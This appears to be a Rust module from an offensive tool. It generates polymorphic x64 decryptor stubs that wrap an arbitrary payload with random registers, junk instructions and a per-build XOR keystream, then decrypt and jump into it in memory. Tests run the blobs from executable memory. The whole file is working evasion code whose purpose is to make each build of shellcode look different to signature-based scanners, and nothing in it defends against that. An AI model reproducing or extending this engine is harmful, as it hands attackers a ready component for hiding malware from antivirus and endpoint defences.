use crate::ghost::error::GhostError;

/// Registers that can be used by generated x64 stubs. `rsp`, `rbp`, `r12` and `r13`
/// are excluded so no instruction needs a SIB byte or a non-zero displacement.
const REGISTER_POOL: [u8; 12] = [0, 1, 2, 3, 6, 7, 8, 9, 10, 11, 14, 15];

const MAX_JUNK_DENSITY: u8 = 8;

fn register_name_for(code: u8) -> &'static str {
    match code {
        0 => "rax",
        1 => "rcx",
        2 => "rdx",
        3 => "rbx",
        6 => "rsi",
        7 => "rdi",
        8 => "r8",
        9 => "r9",
        10 => "r10",
        11 => "r11",
        14 => "r14",
        15 => "r15",
        _ => "unknown",
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct MutationConfig {
    /// Per-build seed; controls register allocation, junk code and payload encryption.
    pub seed: u64,
    /// 0 disables junk insertion; higher values insert more junk instructions per slot.
    pub junk_density: u8,
}

impl Default for MutationConfig {
    fn default() -> Self {
        Self {
            seed: 0x9E37_79B9_7F4A_7C15,
            junk_density: 2,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct RegisterSet {
    pub ptr: u8,
    pub counter: u8,
    pub key: u8,
    pub temp: u8,
}

impl RegisterSet {
    pub fn names(&self) -> [&'static str; 4] {
        [
            register_name_for(self.ptr),
            register_name_for(self.counter),
            register_name_for(self.key),
            register_name_for(self.temp),
        ]
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PolymorphResult {
    /// Position-independent x64 stub followed by the encrypted payload.
    pub blob: Vec<u8>,
    pub seed: u64,
    pub stub_len: usize,
    pub plain_len: usize,
    pub registers: RegisterSet,
    /// Initial state of the xorshift keystream embedded in the stub.
    pub encryption_seed: u64,
}

struct SplitMix64 {
    state: u64,
}

impl SplitMix64 {
    fn new(seed: u64) -> Self {
        Self { state: seed }
    }

    fn next_u64(&mut self) -> u64 {
        self.state = self.state.wrapping_add(0x9E37_79B9_7F4A_7C15);
        let mut z = self.state;
        z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
        z ^ (z >> 31)
    }

    fn range(&mut self, upper: u32) -> u32 {
        if upper == 0 {
            return 0;
        }
        (self.next_u64() % u64::from(upper)) as u32
    }
}

/// XORs `bytes` with the xorshift64 keystream used by the generated decoder stub.
/// The operation is symmetric: applying it twice restores the original bytes.
pub fn keystream_xorshift(seed: u64, bytes: &mut [u8]) {
    let mut key = if seed == 0 {
        0x9E37_79B9_7F4A_7C15
    } else {
        seed
    };
    for byte in bytes.iter_mut() {
        key ^= key >> 33;
        key ^= key << 13;
        *byte ^= (key & 0xFF) as u8;
    }
}

fn emit_rex(out: &mut Vec<u8>, w: bool, reg: u8, rm: u8) {
    let mut rex = 0x40u8;
    if w {
        rex |= 0x08;
    }
    if reg >= 8 {
        rex |= 0x04;
    }
    if rm >= 8 {
        rex |= 0x01;
    }
    out.push(rex);
}

fn emit_modrm(out: &mut Vec<u8>, reg: u8, rm: u8, mode: u8) {
    out.push((mode << 6) | ((reg & 7) << 3) | (rm & 7));
}

fn mov_rr(out: &mut Vec<u8>, dst: u8, src: u8) {
    emit_rex(out, true, src, dst);
    out.push(0x89);
    emit_modrm(out, src, dst, 3);
}

fn mov_r_imm64(out: &mut Vec<u8>, dst: u8, value: u64) {
    emit_rex(out, true, 0, dst);
    out.push(0xB8 + (dst & 7));
    out.extend_from_slice(&value.to_le_bytes());
}

fn mov_r_imm32_zero(out: &mut Vec<u8>, dst: u8, value: u32) {
    if dst >= 8 {
        out.push(0x41);
    }
    out.push(0xB8 + (dst & 7));
    out.extend_from_slice(&value.to_le_bytes());
}

fn shr_imm(out: &mut Vec<u8>, reg: u8, imm: u8) {
    emit_rex(out, true, 0, reg);
    out.push(0xC1);
    emit_modrm(out, 5, reg, 3);
    out.push(imm);
}

fn shl_imm(out: &mut Vec<u8>, reg: u8, imm: u8) {
    emit_rex(out, true, 0, reg);
    out.push(0xC1);
    emit_modrm(out, 4, reg, 3);
    out.push(imm);
}

fn xor_rr(out: &mut Vec<u8>, dst: u8, src: u8) {
    emit_rex(out, true, src, dst);
    out.push(0x31);
    emit_modrm(out, src, dst, 3);
}

fn xor_mem8_reg(out: &mut Vec<u8>, ptr: u8, key: u8) {
    emit_rex(out, false, key, ptr);
    out.push(0x30);
    emit_modrm(out, key, ptr, 0);
}

fn add_r_imm8(out: &mut Vec<u8>, reg: u8, imm: u8) {
    emit_rex(out, true, 0, reg);
    out.push(0x83);
    emit_modrm(out, 0, reg, 3);
    out.push(imm);
}

fn dec_r(out: &mut Vec<u8>, reg: u8) {
    emit_rex(out, true, 0, reg);
    out.push(0xFF);
    emit_modrm(out, 1, reg, 3);
}

fn jnz_rel32(out: &mut Vec<u8>) -> usize {
    out.push(0x0F);
    out.push(0x85);
    let disp_pos = out.len();
    out.extend_from_slice(&[0u8; 4]);
    disp_pos
}

fn jmp_rel32_zero(out: &mut Vec<u8>) {
    out.push(0xE9);
    out.extend_from_slice(&[0u8; 4]);
}

fn lea_rip(out: &mut Vec<u8>, dst: u8) -> usize {
    emit_rex(out, true, dst, 5);
    out.push(0x8D);
    emit_modrm(out, dst, 5, 0);
    let disp_pos = out.len();
    out.extend_from_slice(&[0u8; 4]);
    disp_pos
}

fn emit_junk_op(out: &mut Vec<u8>, rng: &mut SplitMix64) {
    match rng.range(6) {
        0 => out.push(0x90),
        1 => out.extend_from_slice(&[0x66, 0x90]),
        2 => out.extend_from_slice(&[0x0F, 0x1F, 0x00]),
        3 => out.extend_from_slice(&[0x0F, 0x1F, 0x40, 0x00]),
        4 => {
            let r = REGISTER_POOL[rng.range(REGISTER_POOL.len() as u32) as usize];
            mov_rr(out, r, r);
        }
        _ => {
            let r = REGISTER_POOL[rng.range(REGISTER_POOL.len() as u32) as usize];
            emit_rex(out, true, r, r);
            out.push(0x87);
            emit_modrm(out, r, r, 3);
        }
    }
}

fn emit_junk_slot(out: &mut Vec<u8>, rng: &mut SplitMix64, density: u8) {
    if density == 0 {
        return;
    }
    let count = 1 + rng.range(u32::from(density));
    for _ in 0..count {
        emit_junk_op(out, rng);
    }
}

/// Wraps `payload` in a freshly generated position-independent x64 decryptor stub.
///
/// The stub uses a random register set, random junk instructions and a per-seed
/// xorshift keystream, decrypts the appended payload in place, then jumps into it.
pub fn polymorph_x64(
    payload: &[u8],
    config: &MutationConfig,
) -> Result<PolymorphResult, GhostError> {
    if payload.is_empty() {
        return Err(GhostError::Poly(
            "payload must contain at least one byte".to_string(),
        ));
    }
    if payload.len() > u32::MAX as usize {
        return Err(GhostError::Poly(
            "payload exceeds the 32-bit stub counter".to_string(),
        ));
    }
    if config.junk_density > MAX_JUNK_DENSITY {
        return Err(GhostError::Poly(format!(
            "junk_density must be <= {MAX_JUNK_DENSITY}"
        )));
    }

    let mut rng = SplitMix64::new(config.seed ^ 0xA5A5_5A5A_D1B5_4A32);
    let mut pool = REGISTER_POOL;
    for i in (1..pool.len()).rev() {
        let j = rng.range((i + 1) as u32) as usize;
        pool.swap(i, j);
    }
    let registers = RegisterSet {
        ptr: pool[0],
        counter: pool[1],
        key: pool[2],
        temp: pool[3],
    };
    let mut encryption_seed = rng.next_u64() ^ 0x9E37_79B9_7F4A_7C15;
    if encryption_seed == 0 {
        encryption_seed = 0x9E37_79B9_7F4A_7C15;
    }

    let mut out = Vec::with_capacity(payload.len() + 256);
    // ENDBR64 keeps the stub a valid indirect-branch target on CET-capable CPUs.
    out.extend_from_slice(&[0xF3, 0x0F, 0x1E, 0xFA]);
    emit_junk_slot(&mut out, &mut rng, config.junk_density);

    let lea_disp = lea_rip(&mut out, registers.ptr);
    mov_r_imm32_zero(&mut out, registers.counter, payload.len() as u32);
    mov_r_imm64(&mut out, registers.key, encryption_seed);

    let loop_start = out.len();
    emit_junk_slot(&mut out, &mut rng, config.junk_density);
    mov_rr(&mut out, registers.temp, registers.key);
    shr_imm(&mut out, registers.temp, 33);
    xor_rr(&mut out, registers.key, registers.temp);
    mov_rr(&mut out, registers.temp, registers.key);
    shl_imm(&mut out, registers.temp, 13);
    xor_rr(&mut out, registers.key, registers.temp);
    emit_junk_slot(&mut out, &mut rng, config.junk_density);
    xor_mem8_reg(&mut out, registers.ptr, registers.key);
    add_r_imm8(&mut out, registers.ptr, 1);
    emit_junk_slot(&mut out, &mut rng, config.junk_density);
    dec_r(&mut out, registers.counter);
    let jnz_disp_pos = jnz_rel32(&mut out);
    let jnz_end = out.len();
    let back = (loop_start as i64 - jnz_end as i64) as i32;
    out[jnz_disp_pos..jnz_disp_pos + 4].copy_from_slice(&back.to_le_bytes());

    emit_junk_slot(&mut out, &mut rng, config.junk_density);
    jmp_rel32_zero(&mut out);

    let stub_len = out.len();
    let forward = (stub_len as i64 - (lea_disp as i64 + 4)) as i32;
    out[lea_disp..lea_disp + 4].copy_from_slice(&forward.to_le_bytes());

    let mut encrypted = payload.to_vec();
    keystream_xorshift(encryption_seed, &mut encrypted);
    out.extend_from_slice(&encrypted);

    Ok(PolymorphResult {
        blob: out,
        seed: config.seed,
        stub_len,
        plain_len: payload.len(),
        registers,
        encryption_seed,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn rejects_invalid_inputs() {
        assert!(matches!(
            polymorph_x64(&[], &MutationConfig::default()),
            Err(GhostError::Poly(_))
        ));
        assert!(matches!(
            polymorph_x64(
                &[0xC3],
                &MutationConfig {
                    seed: 1,
                    junk_density: MAX_JUNK_DENSITY + 1
                }
            ),
            Err(GhostError::Poly(_))
        ));
    }

    #[test]
    fn stub_structure_matches_rust_keystream() {
        let payload: Vec<u8> = (0..64).map(|i| (i * 7 + 3) as u8).collect();
        let result = polymorph_x64(
            &payload,
            &MutationConfig {
                seed: 0xC0FF_EE00_1234_5678,
                junk_density: 2,
            },
        )
        .unwrap();
        assert_eq!(&result.blob[..4], &[0xF3, 0x0F, 0x1E, 0xFA]);
        assert_eq!(result.stub_len, result.blob.len() - payload.len());
        let mut decrypted = result.blob[result.stub_len..].to_vec();
        keystream_xorshift(result.encryption_seed, &mut decrypted);
        assert_eq!(decrypted, payload);
        assert_eq!(result.registers.names().len(), 4);
    }

    #[test]
    fn different_seeds_change_code_and_data() {
        let payload = [0xB8, 0x2A, 0, 0, 0, 0xC3];
        let a = polymorph_x64(
            &payload,
            &MutationConfig {
                seed: 1,
                junk_density: 2,
            },
        )
        .unwrap();
        let b = polymorph_x64(
            &payload,
            &MutationConfig {
                seed: 2,
                junk_density: 2,
            },
        )
        .unwrap();
        assert_ne!(a.blob, b.blob);
        assert_ne!(a.registers, b.registers);
        assert_ne!(a.encryption_seed, b.encryption_seed);
    }

    #[test]
    fn keystream_is_involutive() {
        let original = b"ghostcluely-payload".to_vec();
        let mut data = original.clone();
        keystream_xorshift(12345, &mut data);
        assert_ne!(data, original);
        keystream_xorshift(12345, &mut data);
        assert_eq!(data, original);
    }
}

#[cfg(all(test, target_os = "linux", target_arch = "x86_64"))]
mod exec_tests {
    use super::*;
    use std::ffi::c_void;

    unsafe extern "C" {
        fn mmap(
            addr: *mut c_void,
            length: usize,
            prot: i32,
            flags: i32,
            fd: i32,
            offset: i64,
        ) -> *mut c_void;
        fn mprotect(addr: *mut c_void, length: usize, prot: i32) -> i32;
        fn munmap(addr: *mut c_void, length: usize) -> i32;
    }

    const PROT_READ: i32 = 1;
    const PROT_WRITE: i32 = 2;
    const PROT_EXEC: i32 = 4;
    const MAP_PRIVATE: i32 = 0x02;
    const MAP_ANONYMOUS: i32 = 0x20;

    #[test]
    fn generated_blobs_decrypt_and_execute_in_memory() {
        // mov eax, 42 ; ret
        let payload = [0xB8u8, 0x2A, 0x00, 0x00, 0x00, 0xC3];
        for seed in [0u64, 1, 42, 0xDEAD_BEEF_CAFE_BABE, 0x1234_5678_9ABC_DEF0] {
            let result = polymorph_x64(
                &payload,
                &MutationConfig {
                    seed,
                    junk_density: 3,
                },
            )
            .unwrap();
            let page = 4096usize;
            let mapped_len = (result.blob.len() + page - 1) & !(page - 1);
            let ptr = unsafe {
                mmap(
                    std::ptr::null_mut(),
                    mapped_len,
                    PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS,
                    -1,
                    0,
                )
            };
            assert_ne!(ptr as isize, -1, "mmap failed");
            unsafe {
                std::ptr::copy_nonoverlapping(
                    result.blob.as_ptr(),
                    ptr as *mut u8,
                    result.blob.len(),
                );
                assert_eq!(
                    mprotect(ptr, mapped_len, PROT_READ | PROT_WRITE | PROT_EXEC),
                    0,
                    "mprotect failed"
                );
            }
            let entry: extern "C" fn() -> i32 =
                unsafe { std::mem::transmute::<*mut c_void, extern "C" fn() -> i32>(ptr) };
            let value = entry();
            unsafe {
                munmap(ptr, mapped_len);
            }
            assert_eq!(value, 42, "seed {seed} produced a broken stub");
        }
    }
}
